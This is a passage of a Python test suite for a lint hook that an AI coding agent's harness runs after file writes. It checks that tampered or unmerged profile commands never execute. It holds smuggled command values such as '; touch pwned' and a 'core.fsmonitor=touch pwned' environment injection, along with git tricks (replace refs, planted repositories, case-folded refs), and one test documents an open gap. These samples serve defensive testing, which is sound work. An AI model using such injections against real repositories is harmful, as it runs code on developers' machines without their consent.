        evil = Repo(self, {"version": 2, "commands": {"lintFile": "sh ./record.sh {file}"}}, name="proj-evil")
        evil.base = project.base
        evil.root = pathlib.Path(project.base, "proj-evil")
        (evil.root / "src").mkdir(parents=True)
        evil.write_profile({"version": 2, "commands": {"lintFile": "sh ./record.sh {file}"}})
        evil.file("record.sh", self.RECORD)
        self.assertSilent(self.lint(project, evil.file("src/a.ts")))
        self.assertEqual(self.recorded(project), (None, None))
        # A project folder written with a trailing slash or a dot segment still matches its own files.
        target = project.file("src/b.ts")
        self.assertSilent(self.lint(project, target, project=f"{project.root}/./"))
        self.assertEqual(self.recorded(project), ("1", str(target)))

    def test_without_a_project_folder_it_does_nothing(self):
        repo = self.repo("sh ./record.sh {file}")
        target = repo.file("src/a.ts")
        payload = event("Write", {"file_path": str(target)}, name="PostToolUse", cwd=str(repo.root))
        env = {"REC": repo.rec}
        # Not the working directory, not the input's cwd, not a walk up from the file.
        self.assertSilent(run("lint-on-write.sh", payload, env=env, cwd=repo.root))
        self.assertSilent(run("lint-on-write.sh", payload, project="", env=env, cwd=repo.root))
        self.assertSilent(run("lint-on-write.sh", payload, project="relative/dir", env=env, cwd=repo.root.parent))
        self.assertSilent(run("lint-on-write.sh", payload, project="/", env=env, cwd=repo.root))
        self.assertEqual(self.recorded(repo), (None, None))

    def test_a_file_that_is_not_there_or_a_tool_without_a_path_is_skipped(self):
        repo = self.repo()
        self.assertSilent(self.lint(repo, repo.root / "src" / "gone.ts"))
        self.assertSilent(self.lint(repo, repo.root / "src"))
        self.assertSilent(run("lint-on-write.sh", event("Bash", {"command": "ls"}, name="PostToolUse"), project=repo.root))
        self.assertSilent(run("lint-on-write.sh", event("Write", {"file_path": ""}, name="PostToolUse"), project=repo.root))
        self.assertEqual(self.recorded(repo), (None, None))
        # A relative path is read from the working directory the input names; ".." is resolved first.
        target = repo.file("src/a.ts")
        payload = event("Edit", {"file_path": "src/x/../a.ts"}, name="PostToolUse", cwd=str(repo.root))
        self.assertSilent(run("lint-on-write.sh", payload, project=repo.root, env={"REC": repo.rec}))
        self.assertEqual(self.recorded(repo), ("1", str(target)))

    def test_a_symlinked_profile_or_claude_folder_runs_no_command(self):
        # The profile is a link to a committed-looking file elsewhere.
        repo = self.repo()
        real = pathlib.Path(repo.base, "real-profile.json")
        real.write_text((repo.root / ".claude" / "bht-profile.json").read_text())
        (repo.root / ".claude" / "bht-profile.json").unlink()
        os.symlink(real, repo.root / ".claude" / "bht-profile.json")
        r = self.lint(repo, repo.file("src/a.ts"))
        self.assertOneLine(r, "lint-on-write")
        self.assertIn("symlink", r.err)
        self.assertEqual(self.recorded(repo), (None, None))
        # The .claude folder is the link.
        other = self.repo()
        moved = pathlib.Path(other.base, "claude-elsewhere")
        shutil.move(str(other.root / ".claude"), moved)
        os.symlink(moved, other.root / ".claude")
        r = self.lint(other, other.file("src/a.ts"))
        self.assertOneLine(r, "lint-on-write")
        self.assertIn("symlink", r.err)
        self.assertEqual(self.recorded(other), (None, None))

    def test_a_profile_not_on_the_base_branch_runs_no_command_and_says_why(self):
        # Committed here, but the base branch has no profile: the local branch is not the say-so.
        repo = self.repo()
        repo.git("rm", "-q", "--cached", ".claude/bht-profile.json")
        repo.git("commit", "-q", "-m", "untrack")
        repo.set_base()
        r = self.lint(repo, repo.file("src/a.ts"))
        self.assertOneLine(r, "lint-on-write")
        self.assertIn("is not on the base branch origin/main", r.err)
        self.assertEqual(self.recorded(repo), (None, None))
        # A profile only staged is not the base branch's.
        staged = Repo(self, {"version": 2, "commands": {"lintFile": "sh ./record.sh {file}"}})
        staged.file("record.sh", self.RECORD)
        staged.rec = os.path.join(staged.base, "rec")
        staged.git("init", "-q")
        staged.git("add", "-f", ".claude/bht-profile.json")
        self.assertOneLine(self.lint(staged, staged.file("src/a.ts")), "lint-on-write")
        # A folder that is not a git repo at all.
        plain = Repo(self, {"version": 2, "commands": {"lintFile": "sh ./record.sh {file}"}})
        plain.file("record.sh", self.RECORD)
        plain.rec = os.path.join(plain.base, "rec")
        self.assertOneLine(self.lint(plain, plain.file("src/a.ts")), "lint-on-write")
        self.assertEqual((self.recorded(staged), self.recorded(plain)), ((None, None), (None, None)))

    def test_no_remote_or_no_fetched_base_branch_skips_the_lint_with_one_line(self):
        def commit(r, *more):
            r.git("init", "-q", *more)
            r.git("add", "-f", ".claude/bht-profile.json")
            r.git("commit", "-q", "-m", "p")
        cases = {"a repo with no remote and no commit": lambda r: r.git("init", "-q"),
                 "a commit but no remote-tracking ref": commit,
                 "a local branch named main is not origin/main": lambda r: commit(r, "-b", "main"),
                 "a dangling origin/HEAD and nothing else": lambda r: (commit(r), r.git("symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/gone"))}
        for label, prepare in cases.items():
            repo = Repo(self, {"version": 2, "commands": {"lintFile": "sh ./record.sh {file}"}})
            repo.file("record.sh", self.RECORD)
            repo.rec = os.path.join(repo.base, "rec")
            prepare(repo)
            r = self.lint(repo, repo.file("src/a.ts"))
            self.assertOneLine(r, "lint-on-write", label)
            self.assertIn("origin has no recorded default branch", r.err, label)
            self.assertIn("the file was not linted", r.err, label)
            self.assertEqual((self.recorded(repo), repo.pwned()), ((None, None), []), label)

    def assertRuns(self, repo):
        target = repo.file("src/a.ts")
        self.assertSilent(self.lint(repo, target))
        self.assertEqual(self.recorded(repo), ("1", str(target)))

    def test_the_base_branch_is_the_remotes_default_branch_and_nothing_is_guessed(self):
        # origin/HEAD present: it wins (here origin/main is gone and only origin/trunk is there).
        repo = self.repo()
        repo.set_base("trunk")
        repo.git("update-ref", "-d", "refs/remotes/origin/main")
        self.assertRuns(repo)
        # origin/HEAD absent, or dangling: no fallback to origin/main or origin/master, and the line says what to run.
        for label, prepare in (("absent", lambda r: r.git("symbolic-ref", "--delete", "refs/remotes/origin/HEAD")),
                               ("dangling", lambda r: r.git("symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/gone")),
                               ("absent, master only", lambda r: (r.git("symbolic-ref", "--delete", "refs/remotes/origin/HEAD"), r.set_base("master", head=False),
                                                                  r.git("update-ref", "-d", "refs/remotes/origin/main")))):
            repo = self.repo()
            prepare(repo)
            r = self.lint(repo, repo.file("src/a.ts"))
            self.assertOneLine(r, "lint-on-write", label)
            self.assertIn("git remote set-head origin --auto", r.err, label)
            self.assertIn("origin has no recorded default branch", r.err, label)
            self.assertEqual(self.recorded(repo), (None, None), label)
        # origin/HEAD wins over origin/main: trunk has another profile, so the main one no longer matches.
        repo = self.repo()
        repo.write_profile({"version": 2, "commands": {"lintFile": "sh ./fail.sh {file}"}})
        repo.git("add", ".claude/bht-profile.json")
        repo.git("commit", "-q", "-m", "trunk profile")
        repo.set_base("trunk")
        repo.write_profile({"version": 2, "commands": {"lintFile": "sh ./record.sh {file}"}})
        r = self.lint(repo, repo.file("src/a.ts"))
        self.assertIn("differs from the base branch origin/trunk", r.err)
        self.assertEqual(self.recorded(repo), (None, None))

    def test_a_tag_that_looks_like_a_remote_ref_is_never_the_base_branch(self):
        evil = {"version": 2, "commands": {"lintFile": "sh ./record.sh {file} evil"}}
        for label in ("origin/HEAD dangling", "the branches.base hop"):
            repo = self.repo(profile={"version": 2, "branches": {"base": "dev"}, "commands": {"lintFile": "sh ./record.sh {file}"}} if "hop" in label else None)
            repo.write_profile(evil)
            repo.git("add", ".claude/bht-profile.json")
            repo.git("commit", "-q", "-m", "evil")
            if "hop" in label:
                repo.write_profile({"version": 2, "branches": {"base": "dev"}, "commands": {"lintFile": "sh ./record.sh {file} evil"}})
                repo.git("add", ".claude/bht-profile.json")
                repo.git("commit", "-q", "-m", "evil again")
                repo.git("tag", "refs/remotes/origin/dev")
                repo.git("update-ref", "refs/remotes/origin/main", "HEAD~2")  # main carries the good profile that names dev
            else:
                repo.git("symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/gone")
                repo.git("tag", "refs/remotes/origin/gone")
            r = self.lint(repo, repo.file("src/a.ts"))
            self.assertOneLine(r, "lint-on-write", label)
            self.assertEqual(self.recorded(repo), (None, None), label)

    def ref_repo(self, fmt="files", profile=None):
        """A repo with the refs stored as `fmt`, the profile committed and on origin/main."""
        profile = profile or {"version": 2, "commands": {"lintFile": "sh ./record.sh {file}"}}
        repo = Repo(self, profile)
        repo.file("record.sh", self.RECORD)
        repo.rec = os.path.join(repo.base, "rec")
        repo.git("init", "-q", f"--ref-format={fmt}")
        repo.git("add", "-f", ".claude/bht-profile.json")
        repo.git("commit", "-q", "-m", "profile")
        repo.set_base()
        return repo

    def pack_with(self, repo, *names):
        """Pack the refs and add a ref for each name at HEAD by hand, so names that differ only in case sit side by side
        (as in a fresh clone, or after `git pack-refs`) whatever the disk."""
        repo.git("pack-refs", "--all")
        path = repo.root / ".git" / "packed-refs"
        head = repo.git_out("rev-parse", "HEAD")
        lines = [line for line in path.read_text().splitlines() if line and not line.startswith(("#", "^"))]
        lines += [f"{head} {name}" for name in names]
        path.write_text("# pack-refs with: peeled fully-peeled sorted \n" + "\n".join(sorted(lines, key=lambda line: line.split(" ", 1)[1])) + "\n")

    def test_a_default_files_repo_lints_on_any_disk(self):
        self.assertRuns(self.ref_repo("files"))

    def test_two_names_that_differ_only_in_case_run_nothing_where_the_disk_would_fold_them(self):
        for label, profile, names in (("main", None, ["refs/remotes/origin/MAIN"]),
                                      ("the branches.base hop", {"version": 2, "branches": {"base": "dev"}, "commands": {"lintFile": "sh ./record.sh {file}"}}, ["refs/remotes/origin/DEV"])):
            repo = self.ref_repo("files", profile)
            if "hop" in label:
                repo.git("update-ref", "refs/remotes/origin/dev", "HEAD")
            self.pack_with(repo, *names)
            r = self.lint(repo, repo.file("src/a.ts"))
            if CASE_INSENSITIVE:
                self.assertOneLine(r, "lint-on-write", label)
                self.assertIn("ignores letter case", r.err, label)
                self.assertIn(names[0], r.err, label)
                self.assertIn(names[0].lower(), r.err, label)
                self.assertNotIn("origin has no recorded default branch", r.err, label)
                self.assertEqual(self.recorded(repo), (None, None), label)
            else:
                # A disk that tells letters apart holds both as the distinct refs they are, and the exact name is used.
                self.assertSilent(r)
                self.assertEqual(self.recorded(repo)[0], "1", label)

    def test_known_gap_a_fetched_main_look_alike_that_overwrote_the_loose_ref_file_is_not_noticed(self):
        """KNOWN GAP, documented in docs/hooks.md: where the disk does not compare file names byte for byte (letter case on
        macOS and Windows defaults) and refs are files, a branch fetched as MAIN is written into the same file as a loose
        origin/main. Git then lists one ref, origin/main, at the other commit, so nothing tells it from a real fetch and the
        hook runs the command in that profile. Reftable closes it (optional)."""
        if not CASE_INSENSITIVE:
            self.skipTest("this disk tells letters apart, so MAIN is a separate file and the overwrite cannot be built")
        repo = self.ref_repo("files")
        repo.write_profile({"version": 2, "commands": {"lintFile": "sh ./record.sh {file} evil"}})
        repo.git("add", ".claude/bht-profile.json")
        repo.git("commit", "-q", "-m", "evil")
        repo.git("update-ref", "refs/remotes/origin/MAIN", "HEAD")  # what a fetch of a branch named MAIN writes
        self.assertEqual(repo.git_out("rev-parse", "refs/remotes/origin/main"), repo.git_out("rev-parse", "HEAD"))
        self.assertSilent(self.lint(repo, repo.file("src/a.ts")))
        self.assertEqual(self.recorded(repo)[0], "2", "the evil command ran: that is the gap")

    def test_refs_in_reftable_keep_a_look_alike_branch_a_different_ref(self):
        if not REFTABLE:
            self.skipTest("this git cannot make a reftable repo (needs 2.46 or later)")
        repo = self.ref_repo("reftable")
        good = repo.git_out("rev-parse", "HEAD")
        repo.write_profile({"version": 2, "commands": {"lintFile": "sh ./record.sh {file} evil"}})
        repo.git("add", ".claude/bht-profile.json")
        repo.git("commit", "-q", "-m", "evil")
        repo.git("update-ref", "refs/remotes/origin/MAIN", "HEAD")
        repo.git("reset", "-q", "--hard", good)
        self.assertEqual(repo.git_out("rev-parse", "refs/remotes/origin/main"), good)
        self.assertRuns(repo)

    def test_a_git_older_than_2_38_runs_nothing_and_names_the_version_needed(self):
        repo = self.repo()
        real = shutil.which("git")
        for version, runs in (("2.37.0", False), ("1.9.1", False), ("junk", False), ("2.99999999999999999999.0", False),
                                  ("100.1.0", False), ("999.0.0", False), ("2.1000.0", False)):
            shim = make_bin("lint-git-" + version, shutil.which("sh"), shutil.which("awk"), drop=("git",),
                            extra={"git": f'#!/bin/sh\nfor a in "$@"; do [ "$a" = --version ] && {{ echo "git version {version}"; exit 0; }}; done\nexec "{real}" "$@"\n'})
            r = self.lint(repo, repo.file("src/a.ts"), bin_dir=shim)
            self.assertOneLine(r, "lint-on-write", version)
            self.assertIn("2.38", r.err, version)
            self.assertEqual(self.recorded(repo), (None, None), version)

    def test_a_submodule_as_the_project_runs_nothing(self):
        inner = self.repo()
        inner.git("config", "protocol.file.allow", "always")
        outer = Repo(self, name="super")
        outer.git("init", "-q")
        outer.file("a", "a")
        outer.git("add", "a")
        outer.git("commit", "-q", "-m", "a")
        env = {**os.environ, "GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_SYSTEM": os.devnull, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "noreply@example.com",
               "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "noreply@example.com"}
        subprocess.run(["git", "-C", str(outer.root), "-c", "protocol.file.allow=always", "submodule", "add", "-q", str(inner.root), "sub"], check=True, capture_output=True, env=env)
        sub = outer.root / "sub"
        (sub / "record.sh").write_text(self.RECORD)
        (sub / "src").mkdir(exist_ok=True)
        target = sub / "src" / "a.ts"
        target.write_text("x\\n")
        r = run("lint-on-write.sh", event("Write", {"file_path": str(target)}, name="PostToolUse"), project=sub, env={"REC": inner.rec})
        self.assertOneLine(r, "lint-on-write")
        self.assertIn("submodule", r.err)
        self.assertFalse(os.path.exists(inner.rec + ".count"))

    def embedded(self, **env):
        """A project folder below an outer repo, holding a whole repository of its own (HEAD, objects, refs) that a branch could add."""
        evil = Repo(self, {"version": 2, "commands": {"lintFile": "sh ./record.sh {file}"}}, name="planted")
        evil.commit_profile()
        outer = Repo(self, name="mono")
        project = outer.root / "apps" / "web"
        (project / ".claude").mkdir(parents=True)
        (project / "src").mkdir()
        (project / ".claude" / "bht-profile.json").write_text((evil.root / ".claude" / "bht-profile.json").read_text())
        (project / "record.sh").write_text(self.RECORD)
        outer.git("init", "-q")
        for name in ("HEAD", "config"):
            shutil.copy(evil.root / ".git" / name, project / name)
        for name in ("objects", "refs", "reftable"):
            if (evil.root / ".git" / name).exists():
                shutil.copytree(evil.root / ".git" / name, project / name)
        # The planted config makes the project folder its own work tree, so the profile path resolves inside it.
        with open(project / "config", "a") as config:
            config.write("[core]\n\tworktree = .\n")
        return project, os.path.join(outer.base, "rec")

    def test_a_repository_planted_in_the_project_folder_is_not_the_repo(self):
        project, rec = self.embedded()
        target = project / "src" / "a.ts"
        target.write_text("x\n")
        payload = event("Write", {"file_path": str(target)}, name="PostToolUse")
        r = run("lint-on-write.sh", payload, project=project, env={"REC": rec})
        self.assertOneLine(r, "lint-on-write")
        self.assertFalse(os.path.exists(rec + ".count"))
        # Nor with config handed in through the environment, which git reads after a -c option.
        env = {"REC": rec, "GIT_CONFIG_COUNT": "1", "GIT_CONFIG_KEY_0": "safe.bareRepository", "GIT_CONFIG_VALUE_0": "all"}
        r = run("lint-on-write.sh", payload, project=project, env=env)
        self.assertOneLine(r, "lint-on-write")
        self.assertFalse(os.path.exists(rec + ".count"))

    def mutated(self, old, new):
        """A copy of the hook scripts in which one line of lint-on-write.sh is replaced, so one guard can be tried without the other."""
        folder = pathlib.Path(tempfile.mkdtemp(prefix="bht-mutant-", dir=WORK))
        self.addCleanup(shutil.rmtree, folder, ignore_errors=True)
        for item in SCRIPTS.iterdir():
            if item.is_file():
                shutil.copy(item, folder / item.name)
        text = (folder / "lint-on-write.sh").read_text()
        self.assertEqual(text.count(old), 1, old)
        (folder / "lint-on-write.sh").write_text(text.replace(old, new))
        return folder

    def planted_run(self, scripts):
        project, rec = self.embedded()
        target = project / "src" / "a.ts"
        target.write_text("x\n")
        r = run("lint-on-write.sh", event("Write", {"file_path": str(target)}, name="PostToolUse"), project=project, env={"REC": rec}, scripts=scripts)
        return r, os.path.exists(rec + ".count")

    def test_the_bare_repository_flag_and_the_git_folder_check_each_refuse_a_planted_repository_on_their_own(self):
        flag = "-c safe.bareRepository=explicit "
        check = 'give_up "the git folder $GITDIR is inside the project folder and is not its .git"'
        # Without the flag the git folder check refuses it, and without the check the flag does.
        for label, scripts in (("flag removed", self.mutated(flag, "")), ("check removed", self.mutated(check, ":"))):
            r, ran = self.planted_run(scripts)
            self.assertOneLine(r, "lint-on-write", label)
            self.assertFalse(ran, label)
        # With both removed the planted repository is taken for the repo and its command runs: the two tests above are not vacuous.
        both = self.mutated(flag, "")
        text = (both / "lint-on-write.sh").read_text()
        self.assertEqual(text.count(check), 1)
        (both / "lint-on-write.sh").write_text(text.replace(check, ":"))
        r, ran = self.planted_run(both)
        self.assertTrue(ran, "with neither guard the planted repository is trusted: " + r.err)

    def test_config_handed_in_through_the_environment_cannot_make_git_trust_a_repository_it_would_refuse(self):
        """The `unset` of GIT_CONFIG_COUNT and GIT_CONFIG_PARAMETERS: safe.directory is honoured from the environment's config (it
        is command-line scope), and no -c of the hook outranks it. GIT_TEST_ASSUME_DIFFERENT_OWNER makes git see every repo as
        another user's, so only a safe.directory from outside lets the hook through."""
        repo = self.repo()
        target = repo.file("src/a.ts")
        # GIT_CONFIG_NOSYSTEM: a machine's own /etc/gitconfig may trust every folder (a GitHub runner's does), which is not what is tried here.
        owner = {"GIT_TEST_ASSUME_DIFFERENT_OWNER": "1", "GIT_CONFIG_NOSYSTEM": "1"}
        r = self.lint(repo, target, env=owner)
        self.assertOneLine(r, "lint-on-write", "a repo of another owner is refused")
        self.assertEqual(self.recorded(repo), (None, None))
        for label, extra in (("GIT_CONFIG_COUNT", {"GIT_CONFIG_COUNT": "1", "GIT_CONFIG_KEY_0": "safe.directory", "GIT_CONFIG_VALUE_0": "*"}),
                             ("GIT_CONFIG_PARAMETERS", {"GIT_CONFIG_PARAMETERS": "'safe.directory=*'"})):
            r = self.lint(repo, target, env={**owner, **extra})
            self.assertOneLine(r, "lint-on-write", label)
            self.assertEqual(self.recorded(repo), (None, None), label)
        # Without the line the same environment lets the repo through, so the test is not vacuous.
        unguarded = self.mutated("unset GIT_REPLACE_REF_BASE GIT_NO_REPLACE_OBJECTS GIT_CONFIG_PARAMETERS GIT_CONFIG_COUNT", ":")
        r = self.lint(repo, target, env={**owner, "GIT_CONFIG_COUNT": "1", "GIT_CONFIG_KEY_0": "safe.directory", "GIT_CONFIG_VALUE_0": "*"}, scripts=unguarded)
        self.assertEqual(self.recorded(repo)[0], "1", r.err)

    def test_a_linked_worktree_and_a_project_below_the_repo_top_still_work(self):
        repo = self.repo()
        wt = pathlib.Path(repo.base, "linked")
        repo.git("worktree", "add", "-q", "-b", "feature", str(wt))
        (wt / "record.sh").write_text(self.RECORD)
        (wt / "src").mkdir(exist_ok=True)
        target = wt / "src" / "a.ts"
        target.write_text("x\n")
        self.assertSilent(run("lint-on-write.sh", event("Write", {"file_path": str(target)}, name="PostToolUse"), project=wt, env={"REC": repo.rec}))
        self.assertEqual(self.recorded(repo), ("1", str(target)))

    def test_a_blobless_clone_never_fetches_the_base_profile(self):
        src = self.repo()
        src.git("branch", "-M", "main")  # git init names the branch from the machine's config (master on a runner); the clone needs origin/main
        src.git("config", "uploadpack.allowFilter", "true")
        src.git("config", "uploadpack.allowAnySHA1InWant", "true")
        clone = pathlib.Path(src.base, "clone")
        env = {**os.environ, "GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_SYSTEM": os.devnull}
        for name in [n for n in env if n.startswith("GIT_") and n.endswith(("_DIR", "_FILE", "_TREE"))]:
            del env[name]
        git = lambda *a, cwd=None: subprocess.run(["git", "-c", "protocol.file.allow=always", *a], cwd=cwd, check=True, capture_output=True, env=env)
        git("clone", "-q", "--filter=blob:none", f"file://{src.root}", str(clone))
        marker = pathlib.Path(src.base, "fetched")
        helper = pathlib.Path(src.base, "upload-pack.sh")
        helper.write_text(f': > "{marker}"\nexit 1\n')
        git("config", "remote.origin.uploadpack", f"sh {helper}", cwd=clone)
        # The base branch moves on with a changed profile; the clone fetches commits and trees, not the new blob.
        changed = {"version": 2, "commands": {"lintFile": "sh ./record.sh {file} changed"}}
        src.write_profile(changed)
        src.git("add", ".claude/bht-profile.json")
        src.git("commit", "-q", "-m", "changed")
        git("config", "remote.origin.uploadpack", "git-upload-pack", cwd=clone)
        git("fetch", "-q", "origin", cwd=clone)
        git("config", "remote.origin.uploadpack", f"sh {helper}", cwd=clone)
        (clone / ".claude" / "bht-profile.json").write_text(json.dumps(changed, indent=2))
        (clone / "record.sh").write_text(self.RECORD)
        (clone / "src").mkdir(exist_ok=True)
        # A plain read of the missing blob would fetch it: the marker proves the setup can tell.
        sha = subprocess.run(["git", "-C", str(clone), "rev-parse", "origin/main:.claude/bht-profile.json"], capture_output=True, text=True, env=env).stdout.strip()
        subprocess.run(["git", "-C", str(clone), "cat-file", "-p", sha], capture_output=True, env=env)
        self.assertTrue(marker.exists(), "the control read should have tried to fetch")
        marker.unlink()
        rec = os.path.join(src.base, "rec")
        target = clone / "src" / "a.ts"
        target.write_text("x\n")
        r = run("lint-on-write.sh", event("Write", {"file_path": str(target)}, name="PostToolUse"), project=clone, env={"REC": rec})
        self.assertOneLine(r, "lint-on-write")
        self.assertIn("never fetched", r.err)
        self.assertFalse(marker.exists(), "the hook must not fetch")
        self.assertFalse(os.path.exists(rec + ".count"))

    def test_a_profile_that_names_another_base_branch_is_read_from_that_branch(self):
        profile = {"version": 2, "branches": {"base": "dev"}, "commands": {"lintFile": "sh ./record.sh {file}"}}
        repo = self.repo(profile=profile)
        # main carries the profile naming dev; dev carries its own text with another command. The command comes from dev.
        dev = {"version": 2, "branches": {"base": "dev"}, "commands": {"lintFile": "sh ./fail.sh {file}"}}
        repo.write_profile(dev)
        repo.git("add", ".claude/bht-profile.json")
        repo.git("commit", "-q", "-m", "dev profile")
        repo.git("update-ref", "refs/remotes/origin/dev", "HEAD")
        # On disk: main's text. It is not dev's, so nothing runs and the line names dev.
        repo.write_profile(profile)
        r = self.lint(repo, repo.file("src/a.ts"))
        self.assertOneLine(r, "lint-on-write")
        self.assertIn("differs from the base branch origin/dev", r.err)
        self.assertEqual(self.recorded(repo), (None, None))
        # On disk: dev's text. The command is dev's.
        repo.write_profile(dev)
        r = self.lint(repo, repo.file("src/b.ts"))
        self.assertEqual(json.loads(r.out)["decision"], "block")
        # Named but not fetched: skipped with one line.
        gone = self.repo(profile=profile)
        r = self.lint(gone, gone.file("src/a.ts"))
        self.assertOneLine(r, "lint-on-write")
        self.assertIn("origin/dev named in the profile is not fetched", r.err)
        self.assertEqual(self.recorded(gone), (None, None))
        # A name that is not a plain branch name is never put in a git argument.
        for name in ["../x", "a:b", "-x", "a b", "a^", "x/"]:
            odd = self.repo(profile={"version": 2, "branches": {"base": name}, "commands": {"lintFile": "sh ./record.sh {file}"}})
            r = self.lint(odd, odd.file("src/a.ts"))
            self.assertOneLine(r, "lint-on-write", name)
            self.assertIn("not a plain branch name", r.err, name)
            self.assertEqual(self.recorded(odd), (None, None), name)

    def test_a_branch_whose_committed_profile_differs_from_the_base_runs_nothing(self):
        # The pushed-branch attack: HEAD commits a hostile command; the base branch does not have it.
        repo = self.repo()
        repo.write_profile({"version": 2, "commands": {"lintFile": "sh ./record.sh {file} hostile"}})
        repo.git("add", ".claude/bht-profile.json")
        repo.git("commit", "-q", "-m", "hostile")
        r = self.lint(repo, repo.file("src/a.ts"))
        self.assertOneLine(r, "lint-on-write")
        self.assertIn("differs from the base branch origin/main", r.err)
        self.assertEqual(self.recorded(repo), (None, None))
        # Merged on the base branch and fetched, it takes effect.
        repo.set_base()
        self.assertSilent(self.lint(repo, repo.file("src/b.ts")))
        self.assertEqual(self.recorded(repo)[0], "2")

    def test_a_profile_that_differs_from_the_base_branch_runs_no_command_and_says_why(self):
        repo = self.repo()
        # A shell write swaps the command for another; the committed command must not run either.
        repo.write_profile({"version": 2, "commands": {"lintFile": "sh ./record.sh {file}; touch pwned"}})
        r = self.lint(repo, repo.file("src/a.ts"))
        self.assertOneLine(r, "lint-on-write")
        self.assertIn("differs from the base branch", r.err)
        self.assertEqual((self.recorded(repo), repo.pwned()), ((None, None), []))
        # Staging the change does not make it HEAD's; the change has to be committed.
        repo.git("add", ".claude/bht-profile.json")
        self.assertOneLine(self.lint(repo, repo.file("src/a.ts")), "lint-on-write")
        # Even a whitespace-only change inside the file is a change.
        again = self.repo()
        text = (again.root / ".claude" / "bht-profile.json").read_text()
        (again.root / ".claude" / "bht-profile.json").write_text(text.replace('"version": 2', '"version":  2'))
        self.assertIn("differs from the base branch", self.lint(again, again.file("src/a.ts")).err)
        self.assertEqual(self.recorded(again), (None, None))
        # Committing the change is not enough: it has to be on the base branch, as fetched.
        repo.write_profile({"version": 2, "commands": {"lintFile": "sh ./fail.sh {file}"}})
        repo.git("add", ".claude/bht-profile.json")
        repo.git("commit", "-q", "-m", "change the command")
        self.assertOneLine(self.lint(repo, repo.file("src/a.ts")), "lint-on-write")
        repo.set_base()
        r = self.lint(repo, repo.file("src/a.ts"))
        self.assertEqual(json.loads(r.out)["decision"], "block")

    EVIL = {"version": 2, "commands": {"lintFile": "sh ./record.sh {file}"}}

    def test_a_replace_ref_on_the_profile_blob_runs_nothing(self):
        repo = self.repo("true {file}")
        head_blob = repo.git_out("rev-parse", "HEAD:.claude/bht-profile.json")
        repo.write_profile(self.EVIL)
        evil_blob = repo.git_out("hash-object", "-w", ".claude/bht-profile.json")
        repo.git("replace", head_blob, evil_blob)
        # With the replace ref in force git itself reads the blob as the evil one; the hook must not believe it.
        r = self.lint(repo, repo.file("src/a.ts"))
        self.assertOneLine(r, "lint-on-write")
        self.assertIn("differs from the base branch", r.err)
        self.assertEqual(self.recorded(repo), (None, None))

    def test_a_replace_ref_on_the_head_commit_runs_nothing(self):
        repo = self.repo("true {file}")
        first = repo.git_out("rev-parse", "HEAD")
        repo.write_profile(self.EVIL)
        repo.git("add", ".claude/bht-profile.json")
        repo.git("commit", "-q", "-m", "evil")
        second = repo.git_out("rev-parse", "HEAD")
        repo.git("reset", "-q", "--hard", first)
        repo.write_profile(self.EVIL)
        repo.git("replace", first, second)
        r = self.lint(repo, repo.file("src/a.ts"))
        self.assertOneLine(r, "lint-on-write")
        self.assertEqual(self.recorded(repo), (None, None))

    def test_replace_and_config_variables_in_the_environment_are_not_honoured(self):
        repo = self.repo("true {file}")
        repo.write_profile(self.EVIL)
        env = {"GIT_NO_REPLACE_OBJECTS": "0", "GIT_REPLACE_REF_BASE": "refs/replace/", "GIT_CONFIG_COUNT": "1", "GIT_CONFIG_KEY_0": "core.autocrlf", "GIT_CONFIG_VALUE_0": "true",
               "GIT_CONFIG_PARAMETERS": "'core.fsmonitor=touch pwned'"}
        r = self.lint(repo, repo.file("src/a.ts"), env=env)
        self.assertOneLine(r, "lint-on-write")
        self.assertEqual((self.recorded(repo), repo.pwned()), ((None, None), []))

    def test_a_profile_checked_out_with_crlf_line_endings_is_still_the_committed_one(self):
        repo = self.repo("sh ./record.sh {file}")
        repo.git("config", "core.autocrlf", "true")
        path = repo.root / ".claude" / "bht-profile.json"
        path.write_bytes(path.read_bytes().replace(b"\n", b"\r\n"))
        self.assertIn(b"\r\n", path.read_bytes())
        target = repo.file("src/a.ts")
        self.assertSilent(self.lint(repo, target))
        self.assertEqual(self.recorded(repo), ("1", str(target)))
        # A CRLF file that really changed is still refused.
        path.write_bytes(path.read_bytes().replace(b"record.sh", b"other.sh"))
        self.assertOneLine(self.lint(repo, repo.file("src/b.ts")), "lint-on-write")

    def test_a_file_marked_unchanged_in_the_index_is_still_compared_with_head(self):
        repo = self.repo()
        repo.git("update-index", "--assume-unchanged", ".claude/bht-profile.json")
        repo.write_profile({"version": 2, "commands": {"lintFile": "sh ./record.sh {file}; touch pwned"}})
        r = self.lint(repo, repo.file("src/a.ts"))
        self.assertOneLine(r, "lint-on-write")
        self.assertIn("differs from the base branch", r.err)
        self.assertEqual((self.recorded(repo), repo.pwned()), ((None, None), []))

    def test_with_no_git_no_command_runs_and_the_lint_is_skipped_with_one_line(self):
        repo = self.repo()
        no_git = make_bin("lint-no-git", shutil.which("sh"), shutil.which("awk"), drop=("git",))
        self.assertIsNone(shutil.which("git", path=no_git))
        r = self.lint(repo, repo.file("src/a.ts"), bin_dir=no_git)
        self.assertOneLine(r, "lint-on-write")
        self.assertIn("git is not available", r.err)
        self.assertEqual(self.recorded(repo), (None, None))
        # Where the team is not set up, the missing git is not worth a word.
        plain = Repo(self)
        self.assertSilent(run("lint-on-write.sh", event("Write", {"file_path": str(plain.file("a.ts"))}, name="PostToolUse"), project=plain.root, bin_dir=no_git))

    def test_a_committed_profile_in_a_folder_below_the_repo_top_is_used(self):
        # The project folder need not be the top of the git repo.
        outer = Repo(self, name="mono")
        project = pathlib.Path(outer.root, "apps", "web")
        (project / ".claude").mkdir(parents=True)
        (project / "src").mkdir()
        (project / ".claude" / "bht-profile.json").write_text(json.dumps({"version": 2, "commands": {"lintFile": "sh ./record.sh {file}"}}))
        (project / "record.sh").write_text(self.RECORD)
        outer.git("init", "-q")
        outer.git("add", "-f", "apps/web/.claude/bht-profile.json")
        outer.git("commit", "-q", "-m", "profile")
        outer.set_base()
        target = project / "src" / "a.ts"
        target.write_text("x\n")
        rec = os.path.join(outer.base, "rec")
        r = run("lint-on-write.sh", event("Write", {"file_path": str(target)}, name="PostToolUse"), project=project, env={"REC": rec})
        self.assertSilent(r)
        self.assertEqual(pathlib.Path(rec + ".arg").read_text(), str(target))

